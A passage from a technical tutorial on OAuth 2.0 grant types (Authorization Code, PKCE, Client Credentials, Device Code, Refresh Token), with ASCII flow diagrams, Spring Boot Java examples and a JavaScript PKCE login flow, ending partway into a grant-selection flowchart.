│  │  5. Refresh Token                                               │    │
│  │     • For: Getting new access tokens                            │    │
│  │     • Used with all above grants                                │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  ⚠️ DEPRECATED GRANTS (DON'T USE)                               │    │
│  ├─────────────────────────────────────────────────────────────────┤    │
│  │                                                                 │    │
│  │  ❌ Implicit Grant                                              │    │
│  │     • Was for: SPAs                                             │    │
│  │     • Problem: Token in URL fragment (exposed in history/logs)  │    │
│  │     • Use instead: Authorization Code + PKCE                    │    │
│  │                                                                 │    │
│  │  ❌ Resource Owner Password (ROPC)                              │    │
│  │     • Was for: Trusted first-party apps                         │    │
│  │     • Problem: User gives password to client (defeats purpose!) │    │
│  │     • Use instead: Authorization Code                           │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 4. AUTHORIZATION CODE GRANT (The Standard)

### Flow Overview

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  AUTHORIZATION CODE GRANT                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  BEST FOR: Web applications with a backend server                       │
│  WHY: Backend can securely store client_secret                          │
│                                                                         │
│                                                                         │
│   ┌──────────┐        ┌──────────┐        ┌──────────┐                  │
│   │   User   │        │  Client  │        │  Auth    │                  │
│   │ (Browser)│        │ (Backend)│        │  Server  │                  │
│   └────┬─────┘        └────┬─────┘        └────┬─────┘                  │
│        │                   │                   │                        │
│        │ 1. Click "Login   │                   │                        │
│        │    with Google"   │                   │                        │
│        │──────────────────►│                   │                        │
│        │                   │                   │                        │
│        │ 2. Redirect to auth server            │                        │
│        │◄──────────────────│                   │                        │
│        │   /authorize?                         │                        │
│        │   client_id=xxx&                      │                        │
│        │   redirect_uri=xxx&                   │                        │
│        │   scope=calendar&                     │                        │
│        │   state=abc123&                       │                        │
│        │   response_type=code                  │                        │
│        │                   │                   │                        │
│        │ 3. Follow redirect───────────────────►│                        │
│        │                   │                   │                        │
│        │                   │     4. Show login │                        │
│        │◄──────────────────────────────────────│                        │
│        │                   │                   │                        │
│        │ 5. Enter credentials                  │                        │
│        │───────────────────────────────────────►│                       │
│        │                   │                   │                        │
│        │                   │     6. Show consent                        │
│        │◄──────────────────────────────────────│                        │
│        │   "Allow Calendly to access calendar?"│                        │
│        │                   │                   │                        │
│        │ 7. Approve        │                   │                        │
│        │───────────────────────────────────────►│                       │
│        │                   │                   │                        │
│        │ 8. Redirect with code                 │                        │
│        │◄──────────────────────────────────────│                        │
│        │   /callback?code=AUTH_CODE&state=abc123                        │
│        │                   │                   │                        │
│        │ 9. Forward code   │                   │                        │
│        │──────────────────►│                   │                        │
│        │                   │                   │                        │
│        │                   │ 10. Exchange code │                        │
│        │                   │     for token     │                        │
│        │                   │──────────────────►│                        │
│        │                   │ POST /token       │                        │
│        │                   │ grant_type=       │                        │
│        │                   │   authorization_code                       │
│        │                   │ code=AUTH_CODE    │                        │
│        │                   │ client_id=xxx     │                        │
│        │                   │ client_secret=xxx │                        │
│        │                   │ redirect_uri=xxx  │                        │
│        │                   │                   │                        │
│        │                   │ 11. Access token  │                        │
│        │                   │◄──────────────────│                        │
│        │                   │ {                 │                        │
│        │                   │  "access_token",  │                        │
│        │                   │  "refresh_token", │                        │
│        │                   │  "expires_in"     │                        │
│        │                   │ }                 │                        │
│        │                   │                   │                        │
│        │ 12. Logged in!    │                   │                        │
│        │◄──────────────────│                   │                        │
│        │                   │                   │                        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Why Two Steps? (Code → Token)

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  WHY NOT JUST RETURN THE TOKEN?                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SECURITY REASON: Front-channel vs Back-channel                         │
│                                                                         │
│  FRONT-CHANNEL (Browser redirect):                                      │
│  • Visible in browser URL/history                                       │
│  • Logged by proxies, firewalls                                         │
│  • Can be intercepted by browser extensions                             │
│  • Less secure                                                          │
│                                                                         │
│  BACK-CHANNEL (Server-to-server):                                       │
│  • Direct HTTPS between servers                                         │
│  • Not visible to user/browser                                          │
│  • Can include client_secret                                            │
│  • More secure                                                          │
│                                                                         │
│                                                                         │
│  THE FLOW:                                                              │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │  Step 1 (Front-channel): Auth code in URL                       │   │
│  │  • Code is SHORT-LIVED (60 seconds)                             │   │
│  │  • Code is ONE-TIME USE                                         │   │
│  │  • Code alone is USELESS (needs client_secret)                  │   │
│  │                                                                 │   │
│  │  Step 2 (Back-channel): Exchange code for token                 │   │
│  │  • Includes client_secret (proves client identity)              │   │
│  │  • Direct HTTPS (not through browser)                           │   │
│  │  • Token never exposed to browser/URL                           │   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  Even if attacker sees auth code, they can't get token without          │
│  the client_secret (which only the legitimate backend has)              │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Spring Boot Implementation (Client Side)

```java
// application.yml - OAuth2 Client Configuration
spring:
  security:
    oauth2:
      client:
        registration:
          google:
            client-id: ${GOOGLE_CLIENT_ID}
            client-secret: ${GOOGLE_CLIENT_SECRET}
            scope:
              - openid
              - email
              - profile
              - https://www.googleapis.com/auth/calendar.readonly
            redirect-uri: "{baseUrl}/login/oauth2/code/{registrationId}"
            authorization-grant-type: authorization_code
        provider:
          google:
            authorization-uri: https://accounts.google.com/o/oauth2/v2/auth
            token-uri: https://oauth2.googleapis.com/token
            user-info-uri: https://www.googleapis.com/oauth2/v3/userinfo
            jwk-set-uri: https://www.googleapis.com/oauth2/v3/certs

// Security Configuration
@Configuration
@EnableWebSecurity
public class OAuth2ClientSecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/login", "/error").permitAll()
                .anyRequest().authenticated()
            )
            .oauth2Login(oauth2 -> oauth2
                .loginPage("/login")
                .defaultSuccessUrl("/dashboard")
                .failureUrl("/login?error")
                .userInfoEndpoint(userInfo -> userInfo
                    .userService(customOAuth2UserService())
                )
            )
            .logout(logout -> logout
                .logoutSuccessUrl("/")
            );
        
        return http.build();
    }
    
    @Bean
    public OAuth2UserService<OAuth2UserRequest, OAuth2User> customOAuth2UserService() {
        DefaultOAuth2UserService delegate = new DefaultOAuth2UserService();
        
        return userRequest -> {
            OAuth2User oauth2User = delegate.loadUser(userRequest);
            
            // Extract user info
            String email = oauth2User.getAttribute("email");
            String name = oauth2User.getAttribute("name");
            
            // Load or create user in your database
            User user = userService.findOrCreate(email, name);
            
            // Return custom principal with additional attributes
            return new CustomOAuth2User(oauth2User, user);
        };
    }
}

// Controller to access protected resource
@RestController
@RequestMapping("/api/calendar")
public class CalendarController {
    
    private final OAuth2AuthorizedClientService clientService;
    private final WebClient webClient;
    
    @GetMapping("/events")
    public List<CalendarEvent> getEvents(
            @AuthenticationPrincipal OAuth2User principal,
            OAuth2AuthenticationToken authentication) {
        
        // Get the stored access token
        OAuth2AuthorizedClient client = clientService.loadAuthorizedClient(
            authentication.getAuthorizedClientRegistrationId(),
            authentication.getName()
        );
        
        String accessToken = client.getAccessToken().getTokenValue();
        
        // Call Google Calendar API
        GoogleCalendarResponse response = webClient.get()
            .uri("https://www.googleapis.com/calendar/v3/calendars/primary/events")
            .header("Authorization", "Bearer " + accessToken)
            .retrieve()
            .bodyToMono(GoogleCalendarResponse.class)
            .block();
        
        return response.getItems();
    }
}
```

---

## 5. AUTHORIZATION CODE + PKCE (For Public Clients)

### The Problem with Public Clients
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  THE PUBLIC CLIENT PROBLEM                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  PUBLIC CLIENTS = Apps that can't keep secrets                          │
│  • Mobile apps (code can be decompiled)                                 │
│  • Single-Page Apps (JavaScript visible to browser)                     │
│  • Desktop apps (can be reverse-engineered)                             │
│                                                                         │
│                                                                         │
│  PROBLEM:                                                               │
│  Authorization Code grant requires client_secret for token exchange     │
│  Public clients CAN'T securely store client_secret!                     │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  Mobile App (APK/IPA can be decompiled)                         │    │
│  │  ├── strings.xml                                                │    │
│  │  │   └── client_secret = "xK9#mP2$vL5..."  ❌ EXPOSED!          │    │
│  │  │                                                              │    │
│  │  SPA (JavaScript in browser)                                    │    │
│  │  ├── bundle.js                                                  │    │
│  │  │   └── const CLIENT_SECRET = "..."  ❌ EXPOSED!               │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  OLD SOLUTION (Deprecated): Implicit Grant                              │
│  • Return token directly in URL fragment                                │
│  • Problem: Token exposed in browser history, logs                      │
│                                                                         │
│  NEW SOLUTION: PKCE (Proof Key for Code Exchange)                       │
│  • Pronounced "pixy"                                                    │
│  • Adds dynamic secret generated per-request                            │
│  • No need to store client_secret                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### How PKCE Works
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  PKCE MECHANISM                                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  STEP 1: Client generates random secret (Code Verifier)                 │
│  ────────────────────────────────────────────────────                   │
│  code_verifier = "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"          │
│  (43-128 chars, random, URL-safe)                                       │
│                                                                         │
│                                                                         │
│  STEP 2: Client creates hash (Code Challenge)                           │
│  ──────────────────────────────────────────────                         │
│  code_challenge = BASE64URL(SHA256(code_verifier))                      │
│  code_challenge = "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"         │
│                                                                         │
│                                                                         │
│  STEP 3: Client sends code_challenge in authorization request           │
│  ───────────────────────────────────────────────────────────            │
│  /authorize?                                                            │
│    client_id=app123&                                                    │
│    redirect_uri=myapp://callback&                                       │
│    code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&          │
│    code_challenge_method=S256&     ← SHA256 hash method                 │
│    response_type=code&                                                  │
│    scope=calendar                                                       │
│                                                                         │
│  Auth server stores code_challenge with the auth code                   │
│                                                                         │
│                                                                         │
│  STEP 4: Client sends code_verifier in token request                    │
│  ─────────────────────────────────────────────────────                  │
│  POST /token                                                            │
│    grant_type=authorization_code&                                       │
│    code=AUTH_CODE&                                                      │
│    client_id=app123&                                                    │
│    redirect_uri=myapp://callback&                                       │
│    code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk            │
│                                                                         │
│                                                                         │
│  STEP 5: Auth server verifies                                           │
│  ────────────────────────────                                           │
│  BASE64URL(SHA256(code_verifier)) == stored code_challenge ?            │
│  If yes → issue token                                                   │
│  If no → reject (someone intercepted the code!)                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Why PKCE Prevents Interception
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  PKCE SECURITY                                          │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  WITHOUT PKCE (Attack possible):                                        │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. Attacker intercepts auth code (e.g., malicious app on phone)│    │
│  │  2. Attacker calls /token with stolen code                      │    │
│  │  3. Attacker gets access token! ❌                              │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  WITH PKCE (Attack prevented):                                          │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. Legitimate app creates code_verifier (kept in memory)       │    │
│  │  2. Legitimate app sends code_challenge (hash) to auth server   │    │
│  │  3. Attacker intercepts auth code                               │    │
│  │  4. Attacker calls /token with stolen code                      │    │
│  │  5. Auth server: "Where's the code_verifier?"                   │    │
│  │  6. Attacker doesn't have it (only hash was transmitted)        │    │
│  │  7. Request rejected! ✅                                        │    │
│  │                                                                 │    │
│  │  The code_verifier NEVER leaves the legitimate client           │    │
│  │  Attacker only saw the HASH, can't reverse it                   │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### PKCE Implementation (SPA Example)


```javascript
// React/JavaScript SPA with PKCE

// Step 1: Generate code verifier and challenge
function generateCodeVerifier() {
  const array = new Uint8Array(32);
  crypto.getRandomValues(array);
  return base64UrlEncode(array);
}

async function generateCodeChallenge(verifier) {
  const encoder = new TextEncoder();
  const data = encoder.encode(verifier);
  const hash = await crypto.subtle.digest('SHA-256', data);
  return base64UrlEncode(new Uint8Array(hash));
}

function base64UrlEncode(buffer) {
  return btoa(String.fromCharCode(...buffer))
    .replace(/\+/g, '-')
    .replace(/\//g, '_')
    .replace(/=+$/, '');
}

// Step 2: Initiate login
async function login() {
  const codeVerifier = generateCodeVerifier();
  const codeChallenge = await generateCodeChallenge(codeVerifier);
  const state = generateCodeVerifier(); // Random state for CSRF
  
  // Store for later (use sessionStorage for security)
  sessionStorage.setItem('pkce_code_verifier', codeVerifier);
  sessionStorage.setItem('oauth_state', state);
  
  const authUrl = new URL('https://auth.example.com/authorize');
  authUrl.searchParams.set('client_id', 'spa-client-123');
  authUrl.searchParams.set('redirect_uri', 'https://myapp.com/callback');
  authUrl.searchParams.set('response_type', 'code');
  authUrl.searchParams.set('scope', 'openid profile email');
  authUrl.searchParams.set('state', state);
  authUrl.searchParams.set('code_challenge', codeChallenge);
  authUrl.searchParams.set('code_challenge_method', 'S256');
  
  // Redirect to auth server
  window.location.href = authUrl.toString();
}

// Step 3: Handle callback
async function handleCallback() {
  const params = new URLSearchParams(window.location.search);
  const code = params.get('code');
  const state = params.get('state');
  
  // Verify state to prevent CSRF
  const savedState = sessionStorage.getItem('oauth_state');
  if (state !== savedState) {
    throw new Error('Invalid state - possible CSRF attack');
  }
  
  // Get stored code verifier
  const codeVerifier = sessionStorage.getItem('pkce_code_verifier');
  
  // Exchange code for token
  const response = await fetch('https://auth.example.com/token', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
    },
    body: new URLSearchParams({
      grant_type: 'authorization_code',
      code: code,
      client_id: 'spa-client-123',
      redirect_uri: 'https://myapp.com/callback',
      code_verifier: codeVerifier,  // PKCE!
    }),
  });
  
  const tokens = await response.json();
  
  // Clean up
  sessionStorage.removeItem('pkce_code_verifier');
  sessionStorage.removeItem('oauth_state');
  
  // Store tokens (access token in memory, refresh in httpOnly cookie ideally)
  return tokens;
}
```

---

## 6. CLIENT CREDENTIALS GRANT (Machine-to-Machine)

### When to Use
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  CLIENT CREDENTIALS GRANT                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  FOR: Machine-to-machine communication (NO USER involved)               │
│                                                                         │
│  USE CASES:                                                             │
│  • Microservice A calling Microservice B                                │
│  • Backend cron job accessing API                                       │
│  • Server processing batch data                                         │
│  • CLI tools running unattended                                         │
│                                                                         │
│                                                                         │
│  KEY DIFFERENCE: No resource owner (user) involvement                   │
│  The CLIENT itself is the resource owner                                │
│                                                                         │
│                                                                         │
│  ┌───────────────────────────────────────────────────────────────────┐ │
│  │                                                                   │ │
│  │   ┌─────────────┐      POST /token         ┌─────────────┐       │ │
│  │   │             │      grant_type=         │             │       │ │
│  │   │   Client    │      client_credentials  │    Auth     │       │ │
│  │   │  (Backend   │  ───────────────────────►│   Server    │       │ │
│  │   │   Service)  │      client_id=xxx       │             │       │ │
│  │   │             │      client_secret=xxx   │             │       │ │
│  │   │             │      scope=api:read      │             │       │ │
│  │   │             │                          │             │       │ │
│  │   │             │      Access Token        │             │       │ │
│  │   │             │  ◄───────────────────────│             │       │ │
│  │   └──────┬──────┘                          └─────────────┘       │ │
│  │          │                                                        │ │
│  │          │ Bearer token                                           │ │
│  │          ▼                                                        │ │
│  │   ┌─────────────┐                                                │ │
│  │   │  Resource   │                                                │ │
│  │   │   Server    │                                                │ │
│  │   │   (API)     │                                                │ │
│  │   └─────────────┘                                                │ │
│  │                                                                   │ │
│  └───────────────────────────────────────────────────────────────────┘ │
│                                                                         │
│  SIMPLE: Just one request to get token!                                │
│  No redirects, no user interaction                                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Implementation

java

```java
// Spring Boot - Client Credentials Grant

// application.yml
spring:
  security:
    oauth2:
      client:
        registration:
          internal-api:
            client-id: ${SERVICE_CLIENT_ID}
            client-secret: ${SERVICE_CLIENT_SECRET}
            authorization-grant-type: client_credentials
            scope: api:read,api:write
        provider:
          internal-api:
            token-uri: https://auth.company.com/oauth/token

// Configuration
@Configuration
public class OAuth2ClientConfig {
    
    @Bean
    public OAuth2AuthorizedClientManager authorizedClientManager(
            ClientRegistrationRepository clientRegistrationRepository,
            OAuth2AuthorizedClientRepository authorizedClientRepository) {
        
        OAuth2AuthorizedClientProvider authorizedClientProvider =
            OAuth2AuthorizedClientProviderBuilder.builder()
                .clientCredentials()  // Enable client credentials
                .refreshToken()       // Enable refresh token
                .build();
        
        DefaultOAuth2AuthorizedClientManager authorizedClientManager =
            new DefaultOAuth2AuthorizedClientManager(
                clientRegistrationRepository, 
                authorizedClientRepository
            );
        
        authorizedClientManager.setAuthorizedClientProvider(authorizedClientProvider);
        
        return authorizedClientManager;
    }
    
    @Bean
    public WebClient webClient(OAuth2AuthorizedClientManager authorizedClientManager) {
        ServletOAuth2AuthorizedClientExchangeFilterFunction oauth2Client =
            new ServletOAuth2AuthorizedClientExchangeFilterFunction(authorizedClientManager);
        
        oauth2Client.setDefaultClientRegistrationId("internal-api");
        
        return WebClient.builder()
            .apply(oauth2Client.oauth2Configuration())
            .build();
    }
}

// Service that calls another API
@Service
public class InternalApiService {
    
    private final WebClient webClient;
    
    // WebClient automatically handles:
    // 1. Getting access token via client credentials
    // 2. Caching token until expiry
    // 3. Refreshing token when expired
    // 4. Adding Bearer token to requests
    
    public UserData getUserData(String userId) {
        return webClient.get()
            .uri("https://api.company.com/users/{id}", userId)
            // Token added automatically!
            .retrieve()
            .bodyToMono(UserData.class)
            .block();
    }
}

// Manual implementation (without Spring OAuth2 client)
@Service
public class ManualClientCredentialsService {
    
    private final WebClient webClient = WebClient.create();
    private String cachedToken;
    private Instant tokenExpiry;
    
    public String getAccessToken() {
        // Return cached token if still valid
        if (cachedToken != null && Instant.now().isBefore(tokenExpiry)) {
            return cachedToken;
        }
        
        // Request new token
        TokenResponse response = webClient.post()
            .uri("https://auth.company.com/oauth/token")
            .contentType(MediaType.APPLICATION_FORM_URLENCODED)
            .body(BodyInserters.fromFormData("grant_type", "client_credentials")
                .with("client_id", clientId)
                .with("client_secret", clientSecret)
                .with("scope", "api:read api:write"))
            .retrieve()
            .bodyToMono(TokenResponse.class)
            .block();
        
        // Cache token
        cachedToken = response.getAccessToken();
        tokenExpiry = Instant.now().plusSeconds(response.getExpiresIn() - 60); // 1 min buffer
        
        return cachedToken;
    }
}
```

---

## 7. DEVICE CODE GRANT (For Input-Constrained Devices)

### The Problem
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  DEVICE CODE GRANT                                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  PROBLEM: Some devices can't easily do OAuth                            │
│  • Smart TVs (no keyboard for typing)                                   │
│  • Gaming consoles                                                      │
│  • CLI tools (no browser)                                               │
│  • IoT devices                                                          │
│  • Printers, media players                                              │
│                                                                         │
│                                                                         │
│  SOLUTION: Device shows code, user enters it on another device          │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │                                                                 │   │
│  │   📺 Smart TV Screen:                                           │   │
│  │   ┌───────────────────────────────────────────────────────────┐│   │
│  │   │                                                           ││   │
│  │   │     To sign in, visit:                                    ││   │
│  │   │                                                           ││   │
│  │   │     https://google.com/device                             ││   │
│  │   │                                                           ││   │
│  │   │     And enter code:                                       ││   │
│  │   │                                                           ││   │
│  │   │            WDJB-MJHT                                       ││   │
│  │   │                                                           ││   │
│  │   └───────────────────────────────────────────────────────────┘│   │
│  │                                                                 │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  📱 User on Phone:                                                      │
│  1. Opens google.com/device                                             │
│  2. Enters code: WDJB-MJHT                                              │
│  3. Logs in to Google                                                   │
│  4. Approves access for "YouTube TV App"                                │
│  5. TV automatically gets signed in!                                    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Device Code Flow
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  DEVICE CODE FLOW                                       │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌──────────┐        ┌──────────┐        ┌──────────┐                   │
│  │  Device  │        │  Auth    │        │   User   │                   │
│  │  (TV)    │        │  Server  │        │ (Phone)  │                   │
│  └────┬─────┘        └────┬─────┘        └────┬─────┘                   │
│       │                   │                   │                         │
│       │ 1. Request device │                   │                         │
│       │    code           │                   │                         │
│       │──────────────────►│                   │                         │
│       │ POST /device/code │                   │                         │
│       │ client_id=xxx     │                   │                         │
│       │ scope=youtube     │                   │                         │
│       │                   │                   │                         │
│       │ 2. Device code +  │                   │                         │
│       │    user code +    │                   │                         │
│       │    verification   │                   │                         │
│       │    URL            │                   │                         │
│       │◄──────────────────│                   │                         │
│       │ {                 │                   │                         │
│       │  "device_code":   │                   │                         │
│       │    "GmRh...",     │                   │                         │
│       │  "user_code":     │                   │                         │
│       │    "WDJB-MJHT",   │                   │                         │
│       │  "verification_uri":                  │                         │
│       │    "google.com/   │                   │                         │
│       │     device",      │                   │                         │
│       │  "interval": 5    │                   │                         │
│       │ }                 │                   │                         │
│       │                   │                   │                         │
│       │ 3. Display code   │                   │                         │
│       │    to user        │                   │                         │
│       │═══════════════════════════════════════►                         │
│       │    "Enter WDJB-MJHT at google.com/device"                       │
│       │                   │                   │                         │
│       │                   │ 4. User visits    │                         │
│       │                   │    URL, enters    │                         │
│       │                   │    code           │                         │
│       │                   │◄──────────────────│                         │
│       │                   │                   │                         │
│       │                   │ 5. User logs in,  │                         │
│       │                   │    approves       │                         │
│       │                   │◄──────────────────│                         │
│       │                   │                   │                         │
│       │ 6. Poll for token │                   │                         │
│       │    (every 5 sec)  │                   │                         │
│       │──────────────────►│                   │                         │
│       │ POST /token       │                   │                         │
│       │ grant_type=       │                   │                         │
│       │  device_code      │                   │                         │
│       │ device_code=GmRh..│                   │                         │
│       │ client_id=xxx     │                   │                         │
│       │                   │                   │                         │
│       │ 7a. If pending:   │                   │                         │
│       │◄──────────────────│                   │                         │
│       │ {"error":         │                   │                         │
│       │  "authorization_  │                   │                         │
│       │   pending"}       │                   │                         │
│       │                   │                   │                         │
│       │ (Device waits,    │                   │                         │
│       │  polls again)     │                   │                         │
│       │                   │                   │                         │
│       │ 7b. If approved:  │                   │                         │
│       │◄──────────────────│                   │                         │
│       │ {                 │                   │                         │
│       │  "access_token",  │                   │                         │
│       │  "refresh_token"  │                   │                         │
│       │ }                 │                   │                         │
│       │                   │                   │                         │
│       │ 8. Success!       │                   │                         │
│       │    TV is logged in│                   │                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Implementation


```java
// CLI Tool with Device Code Grant
public class DeviceCodeAuth {
    
    private static final String AUTH_SERVER = "https://auth.example.com";
    private static final String CLIENT_ID = "cli-tool-123";
    private static final HttpClient httpClient = HttpClient.newHttpClient();
    private static final ObjectMapper mapper = new ObjectMapper();
    
    public static TokenResponse authenticate() throws Exception {
        // Step 1: Request device code
        DeviceCodeResponse deviceCode = requestDeviceCode();
        
        // Step 2: Display instructions to user
        System.out.println("\n========================================");
        System.out.println("To sign in, visit: " + deviceCode.getVerificationUri());
        System.out.println("And enter code: " + deviceCode.getUserCode());
        System.out.println("========================================\n");
        
        // If verification_uri_complete is available, show it
        if (deviceCode.getVerificationUriComplete() != null) {
            System.out.println("Or visit: " + deviceCode.getVerificationUriComplete());
        }
        
        // Step 3: Poll for token
        return pollForToken(deviceCode);
    }
    
    private static DeviceCodeResponse requestDeviceCode() throws Exception {
        String body = "client_id=" + CLIENT_ID + "&scope=openid%20profile%20email";
        
        HttpRequest request = HttpRequest.newBuilder()
            .uri(URI.create(AUTH_SERVER + "/device/code"))
            .header("Content-Type", "application/x-www-form-urlencoded")
            .POST(HttpRequest.BodyPublishers.ofString(body))
            .build();
        
        HttpResponse<String> response = httpClient.send(request, 
            HttpResponse.BodyHandlers.ofString());
        
        return mapper.readValue(response.body(), DeviceCodeResponse.class);
    }
    
    private static TokenResponse pollForToken(DeviceCodeResponse deviceCode) 
            throws Exception {
        
        int interval = deviceCode.getInterval();
        Instant expiry = Instant.now().plusSeconds(deviceCode.getExpiresIn());
        
        while (Instant.now().isBefore(expiry)) {
            Thread.sleep(interval * 1000);
            
            System.out.print(".");  // Show progress
            
            try {
                TokenResponse token = requestToken(deviceCode.getDeviceCode());
                System.out.println("\n✅ Authentication successful!");
                return token;
            } catch (AuthorizationPendingException e) {
                // User hasn't approved yet, keep polling
                continue;
            } catch (SlowDownException e) {
                // Auth server wants us to slow down
                interval += 5;
            } catch (AccessDeniedException e) {
                throw new RuntimeException("User denied access");
            } catch (ExpiredTokenException e) {
                throw new RuntimeException("Device code expired. Please try again.");
            }
        }
        
        throw new RuntimeException("Timeout waiting for user authorization");
    }
    
    private static TokenResponse requestToken(String deviceCode) throws Exception {
        String body = "grant_type=urn:ietf:params:oauth:grant-type:device_code" +
                     "&device_code=" + deviceCode +
                     "&client_id=" + CLIENT_ID;
        
        HttpRequest request = HttpRequest.newBuilder()
            .uri(URI.create(AUTH_SERVER + "/token"))
            .header("Content-Type", "application/x-www-form-urlencoded")
            .POST(HttpRequest.BodyPublishers.ofString(body))
            .build();
        
        HttpResponse<String> response = httpClient.send(request,
            HttpResponse.BodyHandlers.ofString());
        
        JsonNode json = mapper.readTree(response.body());
        
        if (json.has("error")) {
            String error = json.get("error").asText();
            switch (error) {
                case "authorization_pending":
                    throw new AuthorizationPendingException();
                case "slow_down":
                    throw new SlowDownException();
                case "access_denied":
                    throw new AccessDeniedException();
                case "expired_token":
                    throw new ExpiredTokenException();
                default:
                    throw new RuntimeException("OAuth error: " + error);
            }
        }
        
        return mapper.treeToValue(json, TokenResponse.class);
    }
}
```

---

## 8. REFRESH TOKEN GRANT
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  REFRESH TOKEN GRANT                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  PURPOSE: Get new access token without user re-authentication           │
│                                                                         │
│  WHY NEEDED:                                                            │
│  • Access tokens are SHORT-LIVED (minutes to hours)                     │
│  • Don't want to ask user to login every hour                           │
│  • Refresh tokens are LONG-LIVED (days to months)                       │
│                                                                         │
│                                                                         │
│  ┌──────────┐                              ┌──────────┐                 │
│  │  Client  │                              │   Auth   │                 │
│  │          │                              │  Server  │                 │
│  └────┬─────┘                              └────┬─────┘                 │
│       │                                         │                       │
│       │  POST /token                            │                       │
│       │  grant_type=refresh_token               │                       │
│       │  refresh_token=xyz123...                │                       │
│       │  client_id=app123                       │                       │
│       │  client_secret=secret456 (if confidential)                      │
│       │────────────────────────────────────────►│                       │
│       │                                         │                       │
│       │  {                                      │                       │
│       │    "access_token": "new_token",         │                       │
│       │    "refresh_token": "new_refresh",      │                       │
│       │    "expires_in": 3600                   │                       │
│       │  }                                      │                       │
│       │◄────────────────────────────────────────│                       │
│       │                                         │                       │
│                                                                         │
│  REFRESH TOKEN ROTATION (Recommended):                                  │
│  • Each refresh returns a NEW refresh token                             │
│  • Old refresh token is invalidated                                     │
│  • If stolen token is used, legitimate user's next refresh fails        │
│  • This triggers security alert / forced re-auth                        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 9. GRANT TYPE DECISION MATRIX
```
┌─────────────────────────────────────────────────────────────────────────┐
│                  WHICH GRANT TYPE TO USE?                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌────────────────────────────────────────────────────────────────────┐│
│  │ Application Type           │ Grant Type                           ││
│  ├────────────────────────────┼──────────────────────────────────────┤│
│  │ Web App (with backend)     │ Authorization Code                   ││
│  │                            │                                      ││
│  │ SPA (JavaScript)           │ Authorization Code + PKCE            ││
│  │                            │                                      ││
│  │ Native Mobile App          │ Authorization Code + PKCE            ││
│  │                            │                                      ││
│  │ Desktop App                │ Authorization Code + PKCE            ││
│  │                            │                                      ││
│  │ Backend Service            │ Client Credentials                   ││
│  │ (no user)                  │                                      ││
│  │                            │                                      ││
│  │ Microservice-to-           │ Client Credentials                   ││
│  │ Microservice               │                                      ││
│  │                            │                                      ││
│  │ CLI Tool (interactive)     │ Authorization Code + PKCE            ││
│  │                            │ OR Device Code                       ││
│  │                            │                                      ││
│  │ Smart TV / Gaming          │ Device Code                          ││
│  │ Console                    │                                      ││
│  │                            │                                      ││
│  │ IoT Device                 │ Device Code                          ││
│  │                            │ OR Client Credentials                ││
│  └────────────────────────────┴──────────────────────────────────────┘│
│                                                                         │
│                                                                         │
│  ⚠️ NEVER USE:                                                         │
│  • Implicit Grant (deprecated - use PKCE instead)                       │
│  • Resource Owner Password (deprecated - defeats purpose of OAuth)      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Decision Flowchart
```
                    ┌──────────────────────────┐
                    │ Is there a user involved?│
                    └────────────┬─────────────┘
                                 │
              ┌──────────────────┼──────────────────┐
